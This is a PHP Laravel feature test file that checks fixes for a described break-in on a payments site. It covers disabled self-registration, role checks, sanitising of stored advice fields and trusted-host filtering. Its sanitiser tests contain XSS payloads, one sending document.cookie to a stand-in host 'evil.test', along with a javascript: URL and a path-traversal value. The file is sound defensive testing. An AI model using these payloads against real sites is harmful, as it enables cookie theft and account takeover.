<?php

namespace Tests\Feature;

use App\Http\Middleware\HasRole;
use App\Http\Middleware\TrustHosts;
use App\Models\Admin\Advice;
use App\Models\User;
use App\Services\AdviceSigner;
use Illuminate\Foundation\Testing\DatabaseTransactions;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Auth;
use Illuminate\Support\Facades\DB;
use Tests\TestCase;

/**
 * The holes used in the 28 November 2026 break-in stay closed: nobody can create their own
 * account, an account without a working role can't change anything, script code stored in an
 * advice is never sent to the browser, and the site only answers to its own name.
 */
class SecurityHardeningTest extends TestCase
{
    use DatabaseTransactions;

    private function as(string $role): self
    {
        return $this->actingAs(User::whereHas('role', function ($q) use ($role) { $q->where('name', $role); })->firstOrFail());
    }

    private function row(string $table, array $values): int
    {
        return DB::table($table)->insertGetId($values + ['created_at' => now(), 'updated_at' => now()]);
    }

    public function test_nobody_can_create_their_own_account_through_the_api(): void
    {
        $email = 'intruder' . uniqid() . '@example.com';

        $this->postJson('/api/register', ['name' => 'intruder', 'email' => $email, 'password' => 'secret123', 'role_id' => 2])
            ->assertNotFound();

        $this->assertSame(0, DB::table('users')->where('email', $email)->count());
    }

    public function test_nobody_can_create_their_own_account_on_the_site(): void
    {
        $email = 'intruder' . uniqid() . '@example.com';

        $this->get('/register')->assertNotFound();
        $this->post('/register', ['name' => 'intruder', 'email' => $email, 'password' => 'secret123', 'password_confirmation' => 'secret123'])
            ->assertNotFound();

        $this->assertSame(0, DB::table('users')->where('email', $email)->count());
        $this->assertGuest();
    }

    public function test_guests_are_sent_to_sign_in(): void
    {
        foreach (['/home', '/eTransactions', '/eReceipts', '/admin/payees', '/admin/reports'] as $url) {
            $this->get($url)->assertRedirect('/login');
        }
    }

    public function test_an_account_without_a_working_role_cannot_record_or_change_anything(): void
    {
        $payee = $this->row('payees', ['name' => 'Genuine Payee', 'type' => 'COMPANY']);
        $payments = DB::table('transactions')->count();
        $payees = DB::table('payees')->count();

        $this->as('User')->post('/storeTransaction', ['payee_id' => $payee, 'amount' => 5, 'v_date' => '2026-12-01', 'narration' => 'probe'])->assertRedirect('/home');
        $this->as('User')->put('/admin/payees/' . $payee, ['name' => 'Changed', 'type' => 'COMPANY'])->assertRedirect('/home');
        $this->as('User')->post('/admin/payees', ['name' => 'Fake Payee', 'type' => 'COMPANY'])->assertRedirect('/home');
        $this->as('User')->post('/storePayee', ['name' => 'Fake Payee', 'type' => 'COMPANY'])->assertRedirect('/home');
        $this->as('User')->post('/admin/sendSMS', ['message' => 'hello'])->assertRedirect('/home');

        $this->assertSame($payments, DB::table('transactions')->count());
        $this->assertSame($payees, DB::table('payees')->count());
        $this->assertSame('Genuine Payee', DB::table('payees')->find($payee)->name);
    }

    public function test_an_account_without_a_working_role_cannot_open_working_pages(): void
    {
        $pages = ['/admin/transactions', '/admin/payees', '/admin/chequeRecievals', '/admin/receipts', '/admin/receiptCodes',
            '/admin/receiptIncrements', '/admin/pVNumbers', '/admin/accountTypes', '/admin/accountBalances',
            '/admin/getDDFApprovals', '/admin/getSMSForm', '/eTransactions', '/eReceipts'];

        foreach ($pages as $url) {
            $this->as('User')->get($url)->assertRedirect('/home');
        }
    }

    public function test_script_requests_from_the_wrong_role_get_a_plain_refusal(): void
    {
        $this->as('User')->postJson('/storeTransaction', ['payee_id' => 1, 'amount' => 5])->assertForbidden();
    }

    public function test_staff_still_reach_their_own_pages(): void
    {
        $this->as('Front Desk Cashier')->get('/admin/transactions')->assertOk();
        $this->as('Front Desk Cashier')->get('/admin/payees')->assertOk();
        $this->as('Front Desk Cashier')->get('/admin/pVNumbers')->assertOk();
        $this->as('Petty Cashier')->get('/admin/receipts')->assertOk();
        $this->as('Petty Cashier')->get('/admin/receiptCodes')->assertOk();
        $this->as('Cash Book Cashier')->get('/admin/transactions')->assertOk();
        $this->as('Cash Book Cashier')->get('/admin/accountBalances')->assertOk();
        $this->as('Chief Cashier')->get('/admin/chequeRecievals')->assertOk();
        $this->as('Chief Cashier')->get('/admin/getDDFApprovals')->assertOk();
        $this->as('Deputy Director Finance')->get('/admin/getDDFApprovals')->assertOk();
        $this->as('Admin')->get('/admin/payees')->assertOk();
    }

    public function test_everyone_signed_in_still_sees_the_dashboard_register_and_reports(): void
    {
        foreach (['/home', '/admin/advice', '/admin/reports', '/guide'] as $url) {
            $this->as('User')->get($url)->assertOk();
        }
    }

    public function test_the_role_check_lets_only_admin_through_when_no_role_is_listed(): void
    {
        $request = Request::create('/api/genJwt', 'GET', [], [], [], ['HTTP_ACCEPT' => 'application/json']);
        $next = function () { return response('ok'); };

        Auth::setUser(User::whereHas('role', function ($q) { $q->where('name', 'Front Desk Cashier'); })->firstOrFail());
        $this->assertSame(403, (new HasRole)->handle($request, $next)->getStatusCode());

        Auth::setUser(User::whereHas('role', function ($q) { $q->where('name', 'Admin'); })->firstOrFail());
        $this->assertSame(200, (new HasRole)->handle($request, $next)->getStatusCode());
    }

    public function test_script_code_stored_in_an_advice_is_never_sent_to_the_browser(): void
    {
        $advice = new Advice;
        $advice->cc_name = '<img src=x onerror="new Image().src=\'http://evil.test/?c=\'+document.cookie">';
        $advice->cc_role = '<svg/onload="alert(1)">';
        $advice->cc_signature = '<img src=x onerror=alert(1)>';
        $out = AdviceSigner::rendered($advice, AdviceSigner::CHIEF_CASHIER);

        foreach ($out as $html) {
            $this->assertStringNotContainsStringIgnoringCase('onerror', (string) $html);
            $this->assertStringNotContainsStringIgnoringCase('onload', (string) $html);
            $this->assertStringNotContainsStringIgnoringCase('<svg', (string) $html);
            $this->assertStringNotContainsString('evil.test', (string) $html);
        }
        $this->assertSame('', $out['signature']);
    }

    public function test_genuine_signer_details_still_show(): void
    {
        $advice = new Advice;
        $advice->cc_name = '<p>Isabella Agyare-Gyane</p>';
        $advice->cc_role = '<p>CHIEF CASHIER</p>';
        config(['app.url' => 'https://spdpay.cocobod.net']);
        $advice->cc_signature = '<img width="200" height=100 src=https://spdpay.cocobod.net/storage/uploads/5dVAGC4nSbxIFTLVreZ8.png>';
        $out = AdviceSigner::rendered($advice, AdviceSigner::CHIEF_CASHIER);

        $this->assertSame('<p>Isabella Agyare-Gyane</p>', $out['name']);
        $this->assertSame('<p>CHIEF CASHIER</p>', $out['role']);
        $this->assertStringContainsString('src="https://spdpay.cocobod.net/storage/uploads/5dVAGC4nSbxIFTLVreZ8.png"', $out['signature']);
        $this->assertStringStartsWith('<img ', $out['signature']);

        // A name that was saved with its tags turned into visible text reads normally again.
        $advice->cc_name = '&lt;p&gt;Isabella Agyare-Gyane&lt;/p&gt;';
        $this->assertSame('<p>Isabella Agyare-Gyane</p>', AdviceSigner::rendered($advice, AdviceSigner::CHIEF_CASHIER)['name']);

        // The signature picture the application itself writes when someone signs.
        $advice->cc_signature = '<img class="spd-sign-img" width="200" height="100" src="' . e(url('/admin/user-signatures/7/image')) . '" alt="Signature of Test">';
        $this->assertStringContainsString('/admin/user-signatures/7/image"', AdviceSigner::rendered($advice, AdviceSigner::CHIEF_CASHIER)['signature']);
    }

    public function test_signature_pictures_from_other_places_are_dropped(): void
    {
        $advice = new Advice;
        foreach (['<img src="https://evil.test/track.png">', '<img src="javascript:alert(1)">', '<img src="//evil.test/x.png">', '<img src="/storage/../../etc/passwd">'] as $html) {
            $advice->cc_signature = $html;
            $this->assertSame('', AdviceSigner::rendered($advice, AdviceSigner::CHIEF_CASHIER)['signature'], $html);
        }
    }

    public function test_the_site_only_answers_to_the_names_it_is_given(): void
    {
        config(['app.trusted_hosts' => []]);
        $this->assertSame([], (new TrustHosts($this->app))->hosts());

        config(['app.trusted_hosts' => ['spdpay.cocobod.net']]);
        $patterns = (new TrustHosts($this->app))->hosts();
        $this->assertCount(1, $patterns);
        $this->assertSame(1, preg_match('{' . $patterns[0] . '}i', 'spdpay.cocobod.net'));
        $this->assertSame(0, preg_match('{' . $patterns[0] . '}i', 'mybigpay.net'));
        $this->assertSame(0, preg_match('{' . $patterns[0] . '}i', '45.222.207.178'));
        $this->assertSame(0, preg_match('{' . $patterns[0] . '}i', 'spdpay.cocobod.net.evil.test'));
    }
}
